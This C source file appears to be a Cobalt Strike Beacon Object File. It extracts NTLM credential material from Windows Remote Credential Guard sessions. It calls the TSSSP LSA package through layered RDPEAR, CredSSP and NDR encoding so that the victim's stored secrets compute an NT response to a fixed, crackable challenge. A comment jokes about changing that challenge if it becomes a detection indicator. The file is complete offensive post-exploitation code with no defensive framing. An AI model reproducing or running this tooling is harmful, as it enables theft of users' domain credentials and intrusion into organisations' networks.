//dg_ntlm_extract.c ntlm hash extraction via tsremoteguard


#include "beacon.h"
#include "dg_ntlm_extract.h"
#include "dg_api.h"
#include "dg_tssspasn1.h"
#include "dg_crypto.h"

//rdpear magic constant
#define RDPEAR_MAGIC 0x4eacc3c8


//helper to build rdpear header

static RDPEAR_PAYLOAD_HEADER BuildRdpearHeader(uint32_t bodyLen, ULONG_PTR ctxHighPart)
{
    RDPEAR_PAYLOAD_HEADER h;
    h.ProtocolMagic = RDPEAR_MAGIC;
    h.Length = bodyLen;
    h.Version = 0;
    h.Reserved = 0;
    h.TsPkgContext = ctxHighPart;
    return h;
}


//layer 4: lsa tsssp package call

BOOL DgNtlmCallPackageLayer4(
    const DG_BUFFER* input,
    DG_BUFFER* output)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer4: entering, inputLen=%u", input ? input->length : 0);
    DgBufClear(output);

    //connect to LSA
    HANDLE LsaHandle = NULL;
    NTSTATUS status = DgLsaConnectUntrusted(&LsaHandle);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer4: LsaConnectUntrusted returned 0x%08X, handle=0x%p",
        (unsigned)status, LsaHandle);
    if (status < 0 || !LsaHandle) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer4: LsaConnectUntrusted failed");
        return FALSE;
    }

    //lookup TSSSP package
    LSA_STRING PackageName;
    PackageName.Buffer = (PCHAR)"TSSSP";
    PackageName.Length = 5;
    PackageName.MaximumLength = 5;

    ULONG AuthenticationPackage = 0;
    status = DgLsaLookupAuthenticationPackage(LsaHandle, &PackageName, &AuthenticationPackage);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer4: LsaLookupAuthPkg returned 0x%08X, pkgId=%u",
        (unsigned)status, AuthenticationPackage);
    if (status < 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer4: LsaLookupAuthPkg failed");
        KERNEL32$CloseHandle(LsaHandle);
        return FALSE;
    }

    //call the package
    PVOID ReturnBuffer = NULL;
    ULONG ReturnBufferSize = 0;
    NTSTATUS ProtocolStatus = 0;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer4: calling LsaCallAuthPkg, inputLen=%u", input->length);
    status = DgLsaCallAuthenticationPackage(
        LsaHandle,
        AuthenticationPackage,
        (PVOID)input->data,
        (ULONG)input->length,
        &ReturnBuffer,
        &ReturnBufferSize,
        &ProtocolStatus);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer4: LsaCallAuthPkg returned status=0x%08X protoStatus=0x%08X retBufSize=%u retBuf=0x%p",
        (unsigned)status, (unsigned)ProtocolStatus, ReturnBufferSize, ReturnBuffer);

    BOOL ok = FALSE;
    if (status >= 0 && ReturnBuffer && ReturnBufferSize > 0) {
        DgBufInit(output, ReturnBufferSize);
        DgBufAppend(output, (uint8_t*)ReturnBuffer, ReturnBufferSize);
        ok = TRUE;
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer4: success, output len=%u", output->length);
        DgLsaFreeReturnBuffer(ReturnBuffer);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer4: LsaCallAuthPkg failed or no data");
    }

    KERNEL32$CloseHandle(LsaHandle);
    return ok;
}


//layer 3: rdpear wrapper

BOOL DgNtlmCallPackageLayer3(
    const DG_BUFFER* body,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* output)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer3: entering bodyLen=%u ctxHigh=0x%p",
        body ? body->length : 0, (void*)tssspCtxHigh);
    DgBufClear(output);

    //build RDPEAR header
    RDPEAR_PAYLOAD_HEADER hdr = BuildRdpearHeader(body->length, tssspCtxHigh);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer3: RDPEAR hdr built");

    //build payload: header + body
    DG_BUFFER payload = {0};
    DgBufInit(&payload, sizeof(hdr) + body->length);
    DgBufAppend(&payload, (uint8_t*)&hdr, sizeof(hdr));
    DgBufAppend(&payload, body->data, body->length);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer3: payload len=%u", payload.length);

    //call Layer 4
    DG_BUFFER response = {0};
    if (!DgNtlmCallPackageLayer4(&payload, &response)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer3: Layer4 failed");
        DgBufFree(&payload);
        return FALSE;
    }
    DgBufFree(&payload);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer3: Layer4 returned, respLen=%u", response.length);

    //validate response header
    if (response.length < sizeof(RDPEAR_PAYLOAD_HEADER)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer3: response too short (%u < %u)",
            response.length, (uint32_t)sizeof(RDPEAR_PAYLOAD_HEADER));
        DgBufFree(&response);
        return FALSE;
    }

    RDPEAR_PAYLOAD_HEADER* respHdr = (RDPEAR_PAYLOAD_HEADER*)response.data;
    if (respHdr->ProtocolMagic != RDPEAR_MAGIC) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer3: bad magic 0x%08X (expect 0x%08X)",
            respHdr->ProtocolMagic, RDPEAR_MAGIC);
        DgBufFree(&response);
        return FALSE;
    }

    if (respHdr->Length > response.length - sizeof(RDPEAR_PAYLOAD_HEADER)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer3: respHdr->Length too big (%u > %u)",
            respHdr->Length, response.length - (uint32_t)sizeof(RDPEAR_PAYLOAD_HEADER));
        DgBufFree(&response);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer3: RDPEAR response OK, bodyLen=%u", respHdr->Length);

    //extract body from response
    DgBufInit(output, respHdr->Length);
    DgBufAppend(output, response.data + sizeof(RDPEAR_PAYLOAD_HEADER), respHdr->Length);

    DgBufFree(&response);
    return TRUE;
}


//layer 2: tsremoteguardinnerpacket + sealing

BOOL DgNtlmCallPackageLayer2(
    const DG_BUFFER* input,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* output)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer2: entering, inputLen=%u", input ? input->length : 0);
    DgBufClear(output);

    //build TSRemoteGuardInnerPacket
    static const wchar_t PKGNAME_W[] = L"NTLM";

    TSRemoteGuardInnerPacket packet;
    MSVCRT$memset(&packet, 0, sizeof(packet));
    packet.Flags = TSREMOTEGUARDINNERPACKET_HAS_VERSION;  //has version
    packet.Version = TsRemoteGuardv1;

    packet.PackageName.value = (uint8_t*)PKGNAME_W;
    packet.PackageName.length = 4 * sizeof(wchar_t);  // "NTLM" in UTF-16 = 8 bytes

    packet.Buffer.value = input->data;
    packet.Buffer.length = input->length;

    //encode inner packet
    DG_BUFFER innerEncoded = {0};
    if (!DgTsEncodeRemoteGuardInnerPacket(&packet, &innerEncoded)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer2: DgTsEncodeRemoteGuardInnerPacket failed");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer2: innerEncoded len=%u", innerEncoded.length);

    //seal using CredSSP context
    DG_BUFFER sealed = {0};
    if (!DgCredsspWrap(&innerEncoded, &sealed)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer2: DgCredsspWrap failed");
        DgBufFree(&innerEncoded);
        return FALSE;
    }
    DgBufFree(&innerEncoded);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer2: sealed len=%u", sealed.length);

    //call Layer 3
    DG_BUFFER l3Out = {0};
    if (!DgNtlmCallPackageLayer3(&sealed, tssspCtxHigh, &l3Out)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer2: Layer3 failed");
        DgBufFree(&sealed);
        return FALSE;
    }
    DgBufFree(&sealed);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer2: Layer3 returned, outLen=%u", l3Out.length);

    //unseal response
    DG_BUFFER innerPlain = {0};
    if (!DgCredsspUnwrap(&l3Out, &innerPlain)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer2: DgCredsspUnwrap failed");
        DgBufFree(&l3Out);
        return FALSE;
    }
    DgBufFree(&l3Out);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer2: unwrapped, plainLen=%u", innerPlain.length);

    //decode TSRemoteGuardInnerPacket
    TSRemoteGuardInnerPacket* pInner = NULL;
    if (!DgTsDecodeRemoteGuardInnerPacket(innerPlain.data, innerPlain.length, &pInner) || !pInner) {
        DgBufFree(&innerPlain);
        return FALSE;
    }

    //extract buffer from inner packet
    DgBufInit(output, pInner->Buffer.length);
    DgBufAppend(output, pInner->Buffer.value, pInner->Buffer.length);

    DgTsFreeRemoteGuardInnerPacket(pInner);
    DgBufFree(&innerPlain);

    return TRUE;
}


//ntlm ndr encoding

static void NdrWrite8(DG_BUFFER* buf, uint8_t v) {
    DgBufAppendByte(buf, v);
}

static void NdrWrite16(DG_BUFFER* buf, uint16_t v) {
    DgBufAppendByte(buf, (uint8_t)(v & 0xFF));
    DgBufAppendByte(buf, (uint8_t)((v >> 8) & 0xFF));
}

static void NdrWrite32(DG_BUFFER* buf, uint32_t v) {
    DgBufAppendByte(buf, (uint8_t)(v & 0xFF));
    DgBufAppendByte(buf, (uint8_t)((v >> 8) & 0xFF));
    DgBufAppendByte(buf, (uint8_t)((v >> 16) & 0xFF));
    DgBufAppendByte(buf, (uint8_t)((v >> 24) & 0xFF));
}

static void NdrAlignAbs(DG_BUFFER* buf, uint32_t boundary) {
    while (buf->length % boundary != 0) {
        DgBufAppendByte(buf, 0);
    }
}

BOOL DgNtlmEncodeInput(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    DG_BUFFER* encoded)
{
    DgBufClear(encoded);

    if (!input || !input->NtChallenge || !input->Credential) {
        return FALSE;
    }

    NT_CHALLENGE* challenge = input->NtChallenge;
    MSV1_0_REMOTE_ENCRYPTED_SECRETS* cred = input->Credential;
    uint32_t referentCounter = 0x00020000;  //mIDL-style starting referent ID

    //initialize buffer with space for 16-byte header
    DgBufInit(encoded, 256);

    //reserve 16 bytes for headers (will fill in later)
    uint32_t i;
    for (i = 0; i < 16; i++) {
        DgBufAppendByte(encoded, 0);
    }

    uint32_t objectStart = encoded->length;

    //Object buffer starts at offset 16

    //top-level referent pointer ID
    uint32_t topLevelRef = referentCounter;
    referentCounter += 4;
    NdrWrite32(encoded, topLevelRef);

    //ntlmCredIsoRemoteInput structure:
    //CallId (2 bytes) - FC_ENUM16 discriminant
    NdrWrite16(encoded, (uint16_t)input->CallId);
    //Union discriminant repeated (2 bytes)
    NdrWrite16(encoded, (uint16_t)input->CallId);

    //Union arm for CalculateNtResponse:
    //NT_CHALLENGE* pointer (referent ID)
    uint32_t chalRef = referentCounter;
    referentCounter += 4;
    NdrWrite32(encoded, chalRef);

    //MSV1_0_REMOTE_ENCRYPTED_SECRETS* pointer (referent ID)
    uint32_t credRef = referentCounter;
    referentCounter += 4;
    NdrWrite32(encoded, credRef);

    //Deferred pointer data for NT_CHALLENGE (8 bytes fixed)
    DgBufAppend(encoded, challenge->Data, 8);

    //Deferred pointer data for MSV1_0_REMOTE_ENCRYPTED_SECRETS
    //layout: FC_CHAR x3, FC_STRUCTPAD1, FC_ENUM16, FC_EMBEDDED_COMPLEX(20), padding, FC_LONG, FC_POINTER
    NdrWrite8(encoded, cred->NtPasswordPresent);
    NdrWrite8(encoded, cred->LmPasswordPresent);
    NdrWrite8(encoded, cred->ShaPasswordPresent);
    NdrWrite8(encoded, 0);  //fC_STRUCTPAD1 - padding after 3 chars

    //fC_ENUM16 - CredentialKeyType marshaled as 16-bit
    NdrWrite16(encoded, (uint16_t)cred->CredentialKeyType);
    //fC_EMBEDDED_COMPLEX - 20-byte CredentialKeySecret
    DgBufAppend(encoded, cred->CredentialKeySecret, 20);
    //padding to align FC_LONG (EncryptedSize) to 4-byte boundary
    NdrWrite16(encoded, 0);
    //fC_LONG - EncryptedSize
    NdrWrite32(encoded, (uint32_t)cred->EncryptedSize);

    //pointer to EncryptedSecrets (4 bytes in NDR)
    uint32_t encSecretsRef = 0;
    if (cred->EncryptedSecrets && cred->EncryptedSize > 0) {
        encSecretsRef = referentCounter;
        referentCounter += 4;
    }
    NdrWrite32(encoded, encSecretsRef);

    if (encSecretsRef && cred->EncryptedSecrets && cred->EncryptedSize > 0) {
        //conformant array: max count (4 bytes) + data
        NdrWrite32(encoded, (uint32_t)cred->EncryptedSize);
        DgBufAppend(encoded, (uint8_t*)cred->EncryptedSecrets, cred->EncryptedSize);
    }

    //align to 8-byte boundary (trailing padding)
    NdrAlignAbs(encoded, 8);

    //calculate object buffer length
    uint32_t objectLen = encoded->length - objectStart;

    //fill in headers
    //common header (8 bytes) - NDR type serialization version 1
    encoded->data[0] = 0x01;       //version = 1 (NDR)
    encoded->data[1] = 0x10;       //endianness = little-endian
    encoded->data[2] = 0x08;       //commonHeaderLength = 8 (low byte)
    encoded->data[3] = 0x00;       //commonHeaderLength (high byte)
    encoded->data[4] = 0xCC;       //filler
    encoded->data[5] = 0xCC;
    encoded->data[6] = 0xCC;
    encoded->data[7] = 0xCC;

    //private header (8 bytes)
    encoded->data[8]  = (uint8_t)(objectLen & 0xFF);
    encoded->data[9]  = (uint8_t)((objectLen >> 8) & 0xFF);
    encoded->data[10] = (uint8_t)((objectLen >> 16) & 0xFF);
    encoded->data[11] = (uint8_t)((objectLen >> 24) & 0xFF);
    encoded->data[12] = 0x00;      //filler
    encoded->data[13] = 0x00;
    encoded->data[14] = 0x00;
    encoded->data[15] = 0x00;

    return TRUE;
}


//ntlm ndr decoding - midl type pickling format

BOOL DgNtlmDecodeOutput(
    const DG_BUFFER* data,
    NTLM_CALC_NT_RESPONSE_OUTPUT* output)
{
    MSVCRT$memset(output, 0, sizeof(*output));

    if (!data || data->length < 16) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NdrDecodeOutput: data too short for header (%u)",
            data ? data->length : 0);
        return FALSE;
    }

    const uint8_t* buf = data->data;

    //debug: show header bytes
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec hdr[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        buf[0], buf[1], buf[2], buf[3], buf[4], buf[5], buf[6], buf[7],
        buf[8], buf[9], buf[10], buf[11], buf[12], buf[13], buf[14], buf[15]);

    //verify common header - accept both version 1 and 2
    uint8_t version = buf[0];
    uint8_t endian = buf[1];
    if ((version != 0x01 && version != 0x02) || endian != 0x10) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NdrDecodeOutput: invalid header Version=0x%02X Endian=0x%02X",
            version, endian);
        return FALSE;
    }

    //get object buffer length from private header
    uint32_t objLen = *(const uint32_t*)(buf + 8);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec: version=%u objLen=%u totalLen=%u",
        version, objLen, data->length);

    if (16 + objLen > data->length) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NdrDecodeOutput: objLen mismatch (%u + %u > %u)",
            16, objLen, data->length);
        return FALSE;
    }

    const uint8_t* obj = buf + 16;

    //debug: show first 32 bytes of object buffer
    if (objLen >= 32) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec obj[0:16]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            obj[0], obj[1], obj[2], obj[3], obj[4], obj[5], obj[6], obj[7],
            obj[8], obj[9], obj[10], obj[11], obj[12], obj[13], obj[14], obj[15]);
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec obj[16:32]=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
            obj[16], obj[17], obj[18], obj[19], obj[20], obj[21], obj[22], obj[23],
            obj[24], obj[25], obj[26], obj[27], obj[28], obj[29], obj[30], obj[31]);
    }

    uint32_t pos = 0;

    //skip top-level pointer referent ID
    //4 bytes for NDR (version 1), 8 bytes for NDR64 (version 2)
    uint32_t refSize = (version == 0x01) ? 4 : 8;
    pos += refSize;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec: refSize=%u pos after ref=%u", refSize, pos);

    //read CallId (discriminant) - 4 bytes
    if (pos + 4 > objLen) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NdrDecodeOutput: buffer too short for CallId");
        return FALSE;
    }
    output->CallId = *(const uint32_t*)(obj + pos);
    pos += 4;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec: CallId=0x%X pos=%u", output->CallId, pos);

    //read Status - 4 bytes
    if (pos + 4 > objLen) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NdrDecodeOutput: buffer too short for Status");
        return FALSE;
    }
    output->Status = *(const int32_t*)(obj + pos);
    pos += 4;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec: Status=0x%X pos=%u", output->Status, pos);

    //skip union arm selector (2 bytes) - the discriminant is repeated before union data
    pos += 2;
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec: skipped union selector, pos=%u", pos);

    //read NT_RESPONSE (24 bytes) - union arm data
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec: reading NtResponse at pos=%u", pos);
    if (pos + 24 <= objLen) {
        MSVCRT$memcpy(output->NtResponse.Data, obj + pos, 24);
    } else {
        uint32_t avail = (objLen > pos) ? (objLen - pos) : 0;
        if (avail > 0) {
            MSVCRT$memcpy(output->NtResponse.Data, obj + pos, avail);
        }
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDecodeOutput: partial NtResponse read (%u bytes)", avail);
    }

    //debug: show extracted NtResponse bytes
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec NtResp=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        output->NtResponse.Data[0], output->NtResponse.Data[1], output->NtResponse.Data[2],
        output->NtResponse.Data[3], output->NtResponse.Data[4], output->NtResponse.Data[5],
        output->NtResponse.Data[6], output->NtResponse.Data[7], output->NtResponse.Data[8],
        output->NtResponse.Data[9], output->NtResponse.Data[10], output->NtResponse.Data[11]);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NdrDec NtResp2=%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X%02X",
        output->NtResponse.Data[12], output->NtResponse.Data[13], output->NtResponse.Data[14],
        output->NtResponse.Data[15], output->NtResponse.Data[16], output->NtResponse.Data[17],
        output->NtResponse.Data[18], output->NtResponse.Data[19], output->NtResponse.Data[20],
        output->NtResponse.Data[21], output->NtResponse.Data[22], output->NtResponse.Data[23]);

    return TRUE;
}


//layer 1: ntlm calculatentresponse

BOOL DgNtlmCallPackageLayer1(
    const NTLM_CALC_NT_RESPONSE_INPUT* input,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* ntResponseOut)
{
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer1: entering");
    DgBufClear(ntResponseOut);

    //encode input
    DG_BUFFER encodedParams = {0};
    if (!DgNtlmEncodeInput(input, &encodedParams)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer1: DgNtlmEncodeInput failed");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer1: encoded input len=%u", encodedParams.length);

    //build header
    NTLM_CREDISO_REMOTE_HEADER header;
    header.AlwaysOne = 1;
    header.Sequence = 0x1234;
    header.Reserved1 = 0;
    header.Reserved2 = 0;
    header.Reserved3 = 0;

    //prepend header
    DG_BUFFER l2Input = {0};
    DgBufInit(&l2Input, sizeof(header) + encodedParams.length);
    DgBufAppend(&l2Input, (uint8_t*)&header, sizeof(header));
    DgBufAppend(&l2Input, encodedParams.data, encodedParams.length);
    DgBufFree(&encodedParams);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer1: l2Input len=%u", l2Input.length);

    //call Layer 2/3/4
    DG_BUFFER l2Output = {0};
    if (!DgNtlmCallPackageLayer2(&l2Input, tssspCtxHigh, &l2Output)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer1: Layer2 failed");
        DgBufFree(&l2Input);
        return FALSE;
    }
    DgBufFree(&l2Input);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer1: Layer2 returned, outLen=%u", l2Output.length);

    //validate response header
    if (l2Output.length < sizeof(NTLM_CREDISO_REMOTE_HEADER)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer1: response too short (%u < %u)",
            l2Output.length, (uint32_t)sizeof(NTLM_CREDISO_REMOTE_HEADER));
        DgBufFree(&l2Output);
        return FALSE;
    }

    NTLM_CREDISO_REMOTE_HEADER* respHdr = (NTLM_CREDISO_REMOTE_HEADER*)l2Output.data;
    if (respHdr->AlwaysOne != 1 || respHdr->Sequence != 0x1234) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] Layer1: bad response header (one=%u seq=0x%04X)",
            respHdr->AlwaysOne, respHdr->Sequence);
        DgBufFree(&l2Output);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] Layer1: response header OK");

    //strip header
    DG_BUFFER decodedParams = {0};
    DgBufInit(&decodedParams, l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));
    DgBufAppend(&decodedParams,
                l2Output.data + sizeof(NTLM_CREDISO_REMOTE_HEADER),
                l2Output.length - sizeof(NTLM_CREDISO_REMOTE_HEADER));
    DgBufFree(&l2Output);

    //decode output
    NTLM_CALC_NT_RESPONSE_OUTPUT outParams;
    if (!DgNtlmDecodeOutput(&decodedParams, &outParams)) {
        DgBufFree(&decodedParams);
        return FALSE;
    }
    DgBufFree(&decodedParams);

    //validate response
    if (outParams.CallId != RemoteCallNtlmCalculateNtResponse || outParams.Status != 0) {
        return FALSE;
    }

    //return NT response (24 bytes)
    DgBufInit(ntResponseOut, 24);
    DgBufAppend(ntResponseOut, outParams.NtResponse.Data, 24);

    return TRUE;
}


//helper: find ntlm cred buffer in tsremoteguardcreds

static BOOL FindNtlmCredBuffer(
    const TSRemoteGuardCreds* rg,
    const uint8_t** outBuf,
    uint32_t* outLen)
{
    *outBuf = NULL;
    *outLen = 0;

    //check if package name is "NTLM" (case-insensitive)
    //package name is in UTF-16LE

    //check LogonCred
    if (rg->LogonCred.PackageName.value &&
        rg->LogonCred.PackageName.length >= 8 &&
        rg->LogonCred.CredBuffer.value &&
        rg->LogonCred.CredBuffer.length > 0)
    {
        //compare "NTLM" in UTF-16
        const wchar_t* name = (const wchar_t*)rg->LogonCred.PackageName.value;
        if ((name[0] == L'N' || name[0] == L'n') &&
            (name[1] == L'T' || name[1] == L't') &&
            (name[2] == L'L' || name[2] == L'l') &&
            (name[3] == L'M' || name[3] == L'm'))
        {
            *outBuf = rg->LogonCred.CredBuffer.value;
            *outLen = rg->LogonCred.CredBuffer.length;
            return TRUE;
        }
    }

    //check SupplementalCreds
    TSRemoteGuardCreds_supplementalCreds* p = rg->SupplementalCreds;
    while (p) {
        if (p->Value.PackageName.value &&
            p->Value.PackageName.length >= 8 &&
            p->Value.CredBuffer.value &&
            p->Value.CredBuffer.length > 0)
        {
            const wchar_t* name = (const wchar_t*)p->Value.PackageName.value;
            if ((name[0] == L'N' || name[0] == L'n') &&
                (name[1] == L'T' || name[1] == L't') &&
                (name[2] == L'L' || name[2] == L'l') &&
                (name[3] == L'M' || name[3] == L'm'))
            {
                *outBuf = p->Value.CredBuffer.value;
                *outLen = p->Value.CredBuffer.length;
                return TRUE;
            }
        }
        p = p->Next;
    }

    return FALSE;
}


//top-level extraction function

BOOL DgNtlmExtractFromTSCredentials(
    const TSCredentials* creds,
    ULONG_PTR tssspCtxHigh,
    DG_BUFFER* ntResponseOut)
{
    DgBufClear(ntResponseOut);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: entering tssspCtxHigh=0x%p", (void*)tssspCtxHigh);

    if (!creds) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: creds is NULL");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: CredType=%d (expect %d for RemoteGuard)", creds->CredType, TsCredTypeRemoteGuard);
    if (creds->CredType != TsCredTypeRemoteGuard) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: wrong CredType");
        return FALSE;
    }
    if (!creds->Credentials.value || creds->Credentials.length == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: empty Credentials");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: Credentials.length=%u", creds->Credentials.length);

    //dcode TSRemoteGuardCreds
    TSRemoteGuardCreds* rg = NULL;
    if (!DgTsDecodeRemoteGuardCreds(creds->Credentials.value, creds->Credentials.length, &rg) || !rg) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: DgTsDecodeRemoteGuardCreds failed");
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: TSRemoteGuardCreds decoded ok");

    //find NTLM cred buffer
    const uint8_t* ntlmBuf = NULL;
    uint32_t ntlmLen = 0;
    if (!FindNtlmCredBuffer(rg, &ntlmBuf, &ntlmLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: FindNtlmCredBuffer failed");
        DgTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: NTLM buffer len=%u", ntlmLen);

    if (ntlmLen < sizeof(MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER)) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: NTLM buffer too small (%u < %u)",
            ntlmLen, (uint32_t)sizeof(MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER));
        DgTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }

    //parse NTLM header
    const MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER* hdr =
        (const MSV1_0_REMOTE_SUPPLEMENTAL_CREDENTIAL_HEADER*)ntlmBuf;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: hdr->Version=%u (expect %d)", hdr->Version, DG_MsvCredVersion_REMOTE);
    if (hdr->Version != DG_MsvCredVersion_REMOTE) {
        BeaconPrintf(CALLBACK_ERROR, "[DG] NtlmExtract: wrong Version");
        DgTsFreeRemoteGuardCreds(rg);
        return FALSE;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: hdr->Flags=0x%08X EncryptedCredsSize=%u",
        hdr->Flags, hdr->EncryptedCredsSize);

    const uint8_t* encCreds = ntlmBuf + sizeof(*hdr);
    uint32_t encLen = ntlmLen - sizeof(*hdr);

    //build MSV1_0_REMOTE_ENCRYPTED_SECRETS
    MSV1_0_REMOTE_ENCRYPTED_SECRETS secrets;
    MSVCRT$memset(&secrets, 0, sizeof(secrets));

    secrets.NtPasswordPresent = (hdr->Flags & DG_MsvCredFlag_NtPresent) ? 1 : 0;
    secrets.LmPasswordPresent = (hdr->Flags & DG_MsvCredFlag_LmPresent) ? 1 : 0;
    secrets.ShaPasswordPresent = (hdr->Flags & DG_MsvCredFlag_ShaPresent) ? 1 : 0;

    if (hdr->Flags & DG_MsvCredFlag_CredKeyPresent) {
        secrets.CredentialKeyType = hdr->CredentialKeyType;
        MSVCRT$memcpy(secrets.CredentialKeySecret, hdr->CredentialKey, 20);
    } else {
        secrets.CredentialKeyType = DG_MsvCredKey_InvalidCredKey;
        MSVCRT$memset(secrets.CredentialKeySecret, 0, 20);
    }

    secrets.EncryptedSize = hdr->EncryptedCredsSize;
    secrets.EncryptedSecrets = (void*)encCreds;

    //fixed challenge: 1122334455667788 (if this becomes an IOC, you can change it later ;))
    NT_CHALLENGE chal;
    chal.Data[0] = 0x11; chal.Data[1] = 0x22;
    chal.Data[2] = 0x33; chal.Data[3] = 0x44;
    chal.Data[4] = 0x55; chal.Data[5] = 0x66;
    chal.Data[6] = 0x77; chal.Data[7] = 0x88;

    //build input
    NTLM_CALC_NT_RESPONSE_INPUT input;
    input.CallId = RemoteCallNtlmCalculateNtResponse;
    input.NtChallenge = &chal;
    input.Credential = &secrets;

    //call Layer 1
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: calling Layer1");
    BOOL ok = DgNtlmCallPackageLayer1(&input, tssspCtxHigh, ntResponseOut);
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] NtlmExtract: Layer1 returned %d outLen=%u", ok, ntResponseOut->length);

    DgTsFreeRemoteGuardCreds(rg);
    return ok;
}
